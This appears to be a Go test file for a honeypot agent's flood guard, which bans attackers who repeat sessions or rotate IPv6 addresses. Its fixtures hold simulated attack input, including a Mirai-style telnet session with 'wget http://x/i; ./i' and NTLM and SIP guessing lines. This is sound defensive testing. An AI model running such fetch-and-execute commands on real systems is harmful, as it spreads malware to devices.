package agent

import (
	"fmt"
	"testing"
	"time"

	"github.com/tarpit-pro/tarpit-agent/internal/honeypot"
)

func TestFloodGuardRepeatedShape(t *testing.T) {
	g := newFloodGuard()
	now := time.Now()
	mirai := func(pass string) *honeypot.Attack {
		return &honeypot.Attack{SourceIP: "103.26.82.8", TargetPort: 23, Service: "telnet", AttackType: "telnet_dropper",
			Commands: []string{"login admin:" + pass, "enable", "system", "sh", "wget http://x/i; ./i"}}
	}
	for i := 1; i < floodRepeatMax; i++ {
		if why, _ := g.observe(mirai(fmt.Sprint(i)), now.Add(time.Duration(i)*time.Minute)); why != "" {
			t.Fatalf("banned at session %d: %s", i, why)
		}
	}
	if why, _ := g.observe(mirai("last"), now.Add(30*time.Minute)); why == "" {
		t.Fatal("the same loop with only the password changing must be banned at the repeat limit")
	}
	if why, _ := g.observe(mirai("again"), now.Add(31*time.Minute)); why != "" {
		t.Fatal("a source is reported once")
	}
}

func TestFloodGuardRate(t *testing.T) {
	g := newFloodGuard()
	now := time.Now()
	var why string
	for i := 0; i < floodRateMax; i++ {
		why, _ = g.observe(&honeypot.Attack{SourceIP: "85.155.14.60", TargetPort: 8000, Service: "http", Commands: []string{fmt.Sprintf("GET /fuzz%d", i)}}, now.Add(time.Duration(i)*time.Second))
		if why != "" && i < floodRateMax-1 {
			t.Fatalf("rate ban too early at %d", i)
		}
	}
	if why == "" {
		t.Fatal("a fuzzer sending distinct requests must hit the rate limit")
	}
}

func TestFloodGuardSparesInterestingSources(t *testing.T) {
	g := newFloodGuard()
	now := time.Now()
	// A varied, slow source never crosses either line.
	for i := 0; i < 200; i++ {
		a := &honeypot.Attack{SourceIP: "45.1.1.1", TargetPort: 80 + i%50, Service: "http", Commands: []string{fmt.Sprintf("GET /x%d", i)}}
		if why, _ := g.observe(a, now.Add(time.Duration(i)*time.Minute)); why != "" {
			t.Fatalf("slow varied source banned at %d: %s", i, why)
		}
	}
	// Windows reset: 19 identical sessions an hour apart never add up.
	for i := 0; i < 5; i++ {
		for j := 0; j < floodRepeatMax-1; j++ {
			a := &honeypot.Attack{SourceIP: "45.2.2.2", TargetPort: 22, Service: "ssh", Commands: []string{"uname -a"}}
			if why, _ := g.observe(a, now.Add(time.Duration(i)*2*time.Hour+time.Duration(j)*time.Minute)); why != "" {
				t.Fatalf("windowed repeats banned: %s", why)
			}
		}
	}
}

func TestFloodIPv6RotationCountsAsOneSource(t *testing.T) {
	g := newFloodGuard()
	now := time.Now()
	var why string
	var first bool
	for i := 0; i < floodRateMax; i++ {
		ip := fmt.Sprintf("2001:db8:1:2::%x", i+1)
		why, first = g.observe(&honeypot.Attack{SourceIP: ip, TargetPort: 22, Service: "ssh", Commands: []string{fmt.Sprint(i)}}, now.Add(time.Duration(i)*time.Second))
	}
	if why == "" || !first {
		t.Fatalf("rotating addresses in one /64 not caught: %q", why)
	}
	why, first = g.observe(&honeypot.Attack{SourceIP: "2001:db8:1:2::ffff", TargetPort: 22}, now.Add(time.Minute))
	if why == "" || first {
		t.Fatalf("a new address from a flooding /64 must be banned too: %q %v", why, first)
	}
	if why, _ = g.observe(&honeypot.Attack{SourceIP: "2001:db8:1:3::1", TargetPort: 22}, now.Add(time.Minute)); why != "" {
		t.Fatalf("a neighbouring /64 is a different source: %q", why)
	}
	if len(g.sources) != 2 {
		t.Fatalf("sources %d", len(g.sources))
	}
}

// A VNC, RDP or SIP guesser answers a fresh server challenge every session,
// so only the guess line differs; under the rate line it must still be caught.
func TestFloodGuardChallengeResponseGuessing(t *testing.T) {
	cases := map[string]func(i int) *honeypot.Attack{
		"vnc": func(i int) *honeypot.Attack {
			return &honeypot.Attack{SourceIP: "201.79.21.185", TargetPort: 5900, Service: "vnc", AttackType: "vnc_auth",
				Commands: []string{"vnc_version 003.003", fmt.Sprintf("vnc_des %032x:%032x", i, i*7)}}
		},
		"rdp": func(i int) *honeypot.Attack {
			return &honeypot.Attack{SourceIP: "94.26.104.16", TargetPort: 3389, Service: "rdp", AttackType: "rdp_auth",
				Commands: []string{"rdp cookie mstshash=anonymous", "credssp version 6", `ntlm WORKGROUP\Administrator workstation=`,
					fmt.Sprintf("netntlmv2 Administrator::WORKGROUP:%016x:%032x:aa", i, i)}}
		},
		"sip": func(i int) *honeypot.Attack {
			return &honeypot.Attack{SourceIP: "85.215.51.140", TargetPort: 5060, Service: "sip", AttackType: "sip_tollfraud",
				Commands: []string{"INVITE sip:0018026380353@x:5060", "dial 0018026380353",
					fmt.Sprintf(`sip auth Digest username="a%d" nonce="%x"`, i, i)}}
		},
	}
	for name, mk := range cases {
		g := newFloodGuard()
		now := time.Now()
		var why string
		for i := 1; i <= floodRepeatMax; i++ {
			why, _ = g.observe(mk(i), now.Add(time.Duration(i)*5*time.Minute))
		}
		if why == "" {
			t.Errorf("%s: %d guesses in an hour at a slow rate must be banned", name, floodRepeatMax)
		}
	}
}

func TestBanReportsOncePerPeriod(t *testing.T) {
	r := newBanReports()
	now := time.Now()
	every := reportEvery(0)
	if !r.due("1.2.3.4", now, every) {
		t.Fatal("the first session reports")
	}
	if r.due("1.2.3.4", now.Add(time.Hour), every) {
		t.Fatal("a source the collector never blocks must not be reported every session")
	}
	if !r.due("1.2.3.4", now.Add(every), every) {
		t.Fatal("the report is renewed once the period has passed")
	}
	if !r.due("5.6.7.8", now, every) {
		t.Fatal("another source reports on its own")
	}
	if reportEvery(time.Hour) != time.Hour || reportEvery(48*time.Hour) != 24*time.Hour {
		t.Fatal("report period follows the ban duration, capped at a day")
	}
}
